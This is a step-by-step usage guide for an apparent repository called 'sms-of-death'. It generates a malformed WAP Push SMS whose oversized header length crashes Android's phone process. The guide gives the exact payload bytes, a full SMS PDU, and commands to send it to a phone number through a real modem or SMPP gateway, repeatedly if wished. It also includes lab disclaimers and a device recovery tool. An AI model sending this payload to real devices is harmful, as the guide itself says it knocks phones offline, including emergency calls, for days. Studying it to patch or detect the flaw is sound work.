# Usage Guide — Step by Step

Repository: `https://github.com/mm1389m/sms-of-death`

> ⚠ **Laboratory use only.** Test only on a device and SIM you own.
> Any misuse is your responsibility alone and is not connected to this repository or to `mm1389m`.

This guide assumes you cloned the repository and are inside its directory. Everything runs on `python3` and `javac`; the only external dependency is `pyserial`, required for the modem path.

---

## 0. Setup

```bash
git clone https://github.com/mm1389m/sms-of-death.git
cd sms-of-death

python3 -c 'import sys;print(sys.version)'
javac -version
```

The modem path needs `pyserial`. Use a separate environment so you do not touch the system Python:

```bash
python3 -m venv ~/sodvenv
~/sodvenv/bin/pip install pyserial
```

From here on, any command using `--port` must run under `~/sodvenv/bin/python`. The rest work with plain `python3`.

---

## 1. Understand what you built

```bash
python3 wap_push_payload.py
```

Expected output:

```
bytes            01 06 88 80 80 80 00 BE (8)
transaction_id   0x01
pdu_type         0x06 push
header_length    0x80000000 unsigned 2147483648
                 5 uintvar bytes
as_java_int      -2147483648
content_type     0x3E short-integer application/vnd.wap.mms-message
old_decoder      NegativeArraySizeException -2147483648
patched_decoder  RuntimeException caught, RESULT_SMS_GENERIC_ERROR
```

If `as_java_int` is not negative, stop and report the full output.

---

## 2. See which lengths are fatal

```bash
python3 wap_push_payload.py --sweep
```

The boundary is exactly the sign bit:

```
uintvar             signed  bytes                result
0x00000000                0  010600BE             allocates 0 bytes
...
0x7FFFFFFF       2147483647  010687FFFFFF7FBE     allocates 2147483647 bytes, OutOfMemoryError risk
0x80000000      -2147483648  01068880808000BE     NegativeArraySizeException -2147483648
```

Anything at or above `0x80000000` yields a negative length. Below it you get an allocation, and near `0x7FFFFFFF` that allocation is large enough to be fatal on its own.

Build an arbitrary length:

```bash
python3 wap_push_payload.py -l 0x80000000
python3 wap_push_payload.py -l 0xFFFFFFFF --hex
```

Decode a payload:

```bash
python3 wap_push_payload.py --parse 01068880808000BE
```

---

## 3. Watch the real parse path run

```bash
javac -d . SodRepro.java
java -Xmx256m SodRepro
```

The failing frames:

```
decode.vulnerable
  FATAL EXCEPTION: main
  Process: com.android.phone
  java.lang.NegativeArraySizeException: -2147483648
      at SodRepro.decodeVulnerable(SodRepro.java:57)
      at com.android.internal.telephony.WapPushOverSms.dispatchWapPdu
      at com.android.internal.telephony.InboundSmsHandler.processMessagePart
```

The `queue.vulnerable` section models three boots and shows the row staying pending. `queue.patched` shows it cleared on the first pass. The `boundary` section confirms the table from step 2 against the actual JVM.

This is a JVM reproduction, not Android. The line number does not match a real device; only the exception type and its location are meaningful.

---

## 4. Build the real SMS

```bash
python3 sms_deliver.py --dry-run --to +989121234567
```

Output:

```
destination     +989121234567
wsp             01 06 88 80 80 80 00 BE (8 bytes)
udh_port        2948 0x0B84
tp_udl          15 octets
tpdu            0041000C9189191232547600040F0605040B84242201068880808000BE
cmgs_length     28
roundtrip       ok
```

`roundtrip ok` matters: the built PDU was parsed back correctly by the tool's own parser. If that line is missing, do not continue.

Vary the length and port:

```bash
python3 sms_deliver.py --dry-run --header-length 0xFFFFFFFF --to +15551234567
python3 sms_deliver.py --dry-run --port-id 2949
```

Decode any PDU:

```bash
python3 sms_deliver.py --parse 0041000C9189191232547600040F0605040B84242201068880808000BE
```

---

## 5. Send through a real modem

Find the port:

```bash
ls /dev/ttyUSB* /dev/ttyACM*
sudo usermod -aG dialout $USER
```

Log out and back in so the group applies:

```bash
~/sodvenv/bin/python sms_deliver.py --port /dev/ttyUSB0 --to +989121234567 --count 1
```

If the modem does not answer, retry at a lower baud rate:

```bash
~/sodvenv/bin/python sms_deliver.py --port /dev/ttyUSB0 --baud 9600 --to +989121234567
```

Successful run:

```
modem           OK
echo            OK
pdu_mode        ok
storage         AT+CPMS? ...
signal          AT+CSQ ...
[1] accepted    +CMGS: 12
```

`+CMGS` means the modem handed the message to the network. If you see `rejected`, read the error text; it is usually SIM credit or SMS permissions.

Multiple messages:

```bash
~/sodvenv/bin/python sms_deliver.py --port /dev/ttyUSB0 --to +989121234567 --count 5 --delay 10
```

---

## 6. The SMSC path

With access to an SMPP gateway:

```bash
python3 smpp_send.py --host 1.2.3.4 --port 2775 \
    --system-id YOURID --password YOURPW \
    --source 989120000000 --to 989121234567 --dry-run
```

Check the PDU with `--dry-run` first, then drop it:

```bash
python3 smpp_send.py --host 1.2.3.4 --port 2775 \
    --system-id YOURID --password YOURPW \
    --source 989120000000 --to 989121234567
```

Success:

```
bind ok
[1] status 0x00000000 ESME_ROK msg_id=...
```

If `bind` fails, read the status code:

- `ESME_RINVPASWD` — wrong password
- `ESME_RINVSYSID` — wrong system id
- `ESME_RBINDFAIL` — your IP is not on the gateway allowlist

---

## 7. Run the whole chain

```bash
PY=python3 bash verify.sh
```

The script reads the interpreter from `PY`. If `pyserial` lives in the venv:

```bash
PY=~/sodvenv/bin/python bash verify.sh
```

Nothing is sent to any network. It runs payload generation, the boundary sweep, the JVM reproduction, the PDU build, and an SMPP session against a loopback stub on `127.0.0.1:2779`.

To drive the stub by hand, terminal one:

```bash
python3 fake_smsc.py --port 2775
```

Terminal two:

```bash
python3 smpp_send.py --host 127.0.0.1 --port 2775 --to 989121234567
```

---

## 8. Inspect and recover a device

Over USB with `adb`:

```bash
adb devices
```

If the device is listed:

```bash
python3 sod_triage.py check
```

It reports the release, the patch level, and whether the build looks exposed.

Watch for the crash signature:

```bash
python3 sod_triage.py watch --seconds 120
```

The definitive marker:

```
java.lang.NegativeArraySizeException: -2147483648
    at ...WapPushOverSms.decodeWapPdu
```

Inspect the poisoned row first, without changing anything:

```bash
python3 sod_triage.py recover
```

If a row matches and the device is rooted:

```bash
python3 sod_triage.py recover --apply
```

That deletes only rows carrying the exact eight bytes. To empty the whole raw table instead — riskier, legitimate unsent messages go too:

```bash
python3 sod_triage.py recover --apply --all
```

Without root the delete is refused, and the tool says so. The other routes are booting into recovery or using a debuggable build.

---

## 9. Recommended order for a first run

1. `python3 wap_push_payload.py`
2. `python3 wap_push_payload.py --sweep`
3. `javac -d . SodRepro.java && java SodRepro`
4. `python3 sms_deliver.py --dry-run --to <your own number>`
5. `PY=python3 bash verify.sh`
6. Only then touch a modem or an SMSC

Steps 1 through 5 affect no device. Step 6 is the only one that sends a real message.

---

## 10. Troubleshooting

**No AT response** — wrong port or baud, or the modem is not in AT mode. Check with `screen`:

```bash
screen /dev/ttyUSB0 115200
```

Type `AT`. If you do not get `OK`, the problem is the cable or the driver, not this tool.

**Permission denied on `/dev/ttyUSB0`** — you are not in the `dialout` group. Run the command from step 5 and log in again.

**pyserial required** — you used the system `python3`. Use `~/sodvenv/bin/python`.

**no row carries the PoC bytes** — the device was already cleaned, the raw table is not readable, or the message never arrived. Run `sod_triage.py recover` without `--apply` to see what is there.

**roundtrip ok missing** — the built PDU does not parse back. That should not happen; keep the full output.

---

## 11. Where this package actually ends

There is no software-only injection path into a stock device. The port `2948` addressing has to arrive over the network before Android's telephony framework handles it. That leaves exactly two real routes: a modem with a SIM, or an SMPP gateway. Everything else is simulation.

`fake_smsc.py` is a stub with no authentication. It is useful for checking PDU structure and nothing else.

Do not run any of this against a number you do not own. This is a DoS: calls drop, including emergency calls, and the device can stay unusable for days.
